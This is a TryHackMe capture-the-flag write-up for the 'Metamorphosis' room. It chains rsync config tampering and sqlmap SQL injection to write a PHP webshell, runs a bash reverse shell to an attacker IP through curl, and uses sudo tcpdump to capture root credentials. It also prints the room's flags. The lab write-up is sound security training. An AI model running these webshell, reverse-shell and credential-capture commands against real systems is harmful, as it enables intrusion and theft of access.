---
tags:
  - CTF
  - TryHackMe
  - writeup
  - config-tampering
  - credential-capture
  - linux
  - pspy
  - rsync
  - sqli
  - sqlmap
  - tcpdump
  - web
  - linux-privesc
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  user: 4ce794a9d0019c1f684e07556821e0b0
  root: 7ffca2ec63534d165525bf37d91b4ff4
---

# Metamorphosis — TryHackMe

## Summary
Apache default page on port 80 hides an `/admin` panel locked to "development environment" only. rsync on port 873 exposes a `Conf` share with `webapp.ini` — edit the env variable from `production` to `dev`, upload it back, unlock the admin panel. SQLi in the admin panel yields a PHP webshell. As `www-data`, discover a cron job via pspy running as root that passes credentials in a command — capture them with tcpdump. Use those credentials to get root.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `4ce794a9d0019c1f684e07556821e0b0` |
| Root flag | `7ffca2ec63534d165525bf37d91b4ff4` |

---

## Enumeration
```bash
echo "<IP> metamorphosis.thm" >> /etc/hosts

nmap -sVC -T4 <IP>
# 22/SSH, 80/HTTP (Apache default), 139/445 SMB, 873 rsync

# Web: /admin returns 403 Forbidden
# Page source comment: "admin only available in dev environment"

# SMB: no accessible shares (anonymous denied)
```

---

## Step 1 — rsync Enumeration → Config Download

```bash
# List rsync modules (no auth required)
rsync rsync://metamorphosis.thm/
# Conf   All Confs

# List files in Conf share
rsync -av --list-only rsync://metamorphosis.thm/Conf
# webapp.ini, mysql.ini, etc.

# Download webapp.ini
rsync -v rsync://metamorphosis.thm/Conf/webapp.ini ./webapp.ini
cat webapp.ini
# [webapp]
# env = production
# user = tom
# password = cat
```

---

## Step 2 — Edit Config → Enable Dev Environment → Admin Access

```bash
# Edit webapp.ini: change env = production → env = dev
sed -i 's/env = production/env = dev/' webapp.ini

# Upload modified config back
rsync -v webapp.ini rsync://metamorphosis.thm/Conf/webapp.ini
```

> [!important] rsync Write Access = Config Tampering
> Unauthenticated rsync with write access lets you download configs, modify them, and re-upload. The web app reads from the same path -- changes take effect on the next request. No code injection needed.

Now browse to `http://metamorphosis.thm/admin` — panel is accessible. Enter `tom` in the username field to confirm credentials.

---

## Step 3 — SQLi via sqlmap → PHP Webshell

```bash
# Test admin panel for SQL injection
sqlmap -u "http://metamorphosis.thm/admin/index.php" \
  --data "username=FUZZ" \
  --level 5 --risk 3 \
  --batch --dbs --forms

# Enumerate databases → find web-relevant DB
# Dump tables for credentials or file write capability

# Write a PHP webshell via SQLi INTO OUTFILE
sqlmap -u "http://metamorphosis.thm/admin/index.php" \
  --data "username=FUZZ" \
  --level 5 --risk 3 \
  --sql-query "SELECT '<?php system(\$_GET[\"cmd\"]); ?>' INTO OUTFILE '/var/www/html/shell.php'"

# Trigger webshell
curl "http://metamorphosis.thm/shell.php?cmd=id"
# uid=33(www-data)

# Upgrade to reverse shell
nc -lvnp 4444
curl "http://metamorphosis.thm/shell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/<YOUR_IP>/4444+0>%261'"

# User flag
cat /home/*/user.txt
# 4ce794a9d0019c1f684e07556821e0b0
```

> [!tip] SQLi INTO OUTFILE for Webshells
> When the MySQL user has `FILE` privilege and the webroot is writable, `SELECT ... INTO OUTFILE` converts SQL injection into arbitrary file write. Write a PHP webshell directly to the webroot for instant RCE.

---

## Step 4 — pspy → Credential Capture via tcpdump → Root

```bash
# www-data can run tcpdump (check sudo -l or file capabilities)
sudo -l
# (root) NOPASSWD: /usr/sbin/tcpdump

# Run pspy to identify what processes run as root
wget http://<YOUR_IP>/pspy64 -O /tmp/pspy64
chmod +x /tmp/pspy64
/tmp/pspy64
# Reveals: cron job running a command that includes credentials in plaintext
# e.g.: python script or curl posting credentials to internal service
```

```bash
# Capture traffic on loopback to intercept cleartext credentials
sudo tcpdump -i lo -A
# OR capture to file and grep
sudo tcpdump -i lo -w /tmp/cap.pcap &
# Wait for cron → stop capture
sudo tcpdump -r /tmp/cap.pcap -A | grep -i "pass\|user\|auth"
# Credentials captured in plaintext
```

> [!note] sudo tcpdump on Loopback Captures Cron Credentials
> When `www-data` has `sudo NOPASSWD` for tcpdump, capture loopback traffic (`-i lo`) to intercept cleartext credentials passed by cron jobs or internal services. This is equivalent to Wireshark on the server.

```bash
# Use captured credentials to su to root
su root
# or ssh root@localhost with captured password

cat /root/root.txt
# 7ffca2ec63534d165525bf37d91b4ff4
```

---

## Attack Chain Summary

```
Port 873 rsync → Conf share (no auth)
  → Download webapp.ini → credentials + env=production
  → Edit env=dev → upload back → /admin panel unlocked

  → /admin SQL injection (sqlmap)
  → INTO OUTFILE → write PHP webshell to webroot
  → curl webshell → www-data shell → user flag

  → pspy: root cron passes credentials in cleartext
  → www-data can run tcpdump (sudo NOPASSWD)
  → tcpdump -i lo → capture credentials
  → su root → root flag
```

---

## Key Concepts

**rsync unauthenticated access**
rsync is a file synchronization protocol that can expose directory listings and allow file downloads/uploads without authentication when not properly secured. Port 873 with an open module (no `secrets file` configured) is effectively an open SMB share — list, download, and upload freely.

**Config file tampering via rsync**
Downloading a config, modifying an environment variable, and re-uploading it is a configuration manipulation attack. The web app reads the config from the shared filesystem path — changes take effect on the next request. No code injection required, just understanding the application's logic.

**SQLi → file write (INTO OUTFILE)**
MySQL/MariaDB's `INTO OUTFILE` writes query results to a file on disk when the DB user has `FILE` privilege and the destination path is writable by MySQL. Combined with SQLi, this writes arbitrary content (like a PHP webshell) to the webroot — converting a SQL vulnerability into RCE.

**tcpdump for credential capture**
When a cron job or service sends credentials over the network (even on loopback/localhost), `tcpdump` captures the raw traffic. If `www-data` has sudo for tcpdump, capturing loopback traffic reveals cleartext HTTP, FTP, or custom protocol credentials that cron jobs might pass. This is equivalent to Wireshark on the server itself.

---

## Tools

| Tool | Purpose |
|---|---|
| `rsync` | Enumerate and modify remote config files |
| `sqlmap` | Automated SQL injection + file write |
| `pspy` | Detect cron jobs and their runtime arguments |
| `tcpdump` | Capture loopback traffic to intercept credentials |

---

## Lessons Learned

1. **rsync without authentication is a write primitive, not just read.** Attackers can upload modified config files, replace scripts, or plant backdoors. rsync shares should require authentication and ideally be restricted to known source IPs.

2. **Environment variables in config files can unlock hidden attack surface.** The `/admin` panel existed but was gated by a single config value. Always check page source for environment comments, and always check what config files control access to restricted areas.

3. **MySQL FILE privilege enables RCE via SQLi.** `SELECT ... INTO OUTFILE` turns a SQL injection into arbitrary file write if MySQL runs with write access to the webroot. Principle of least privilege: the DB user should never have FILE privilege.

4. **Credentials passed as CLI arguments appear in process listings and traffic.** Cron jobs that curl or script credentials as positional arguments are visible to `pspy` and `tcpdump`. Credentials should be passed via files, environment variables, or secure channels — never as command-line arguments.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `sqlmap` | SQL injection automation |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |
| `pspy` | Process monitoring without root |
| `mysql` | Database access / credential harvesting |
| `FTP` | File transfer |

---

*TryHackMe — Metamorphosis | Pwned*
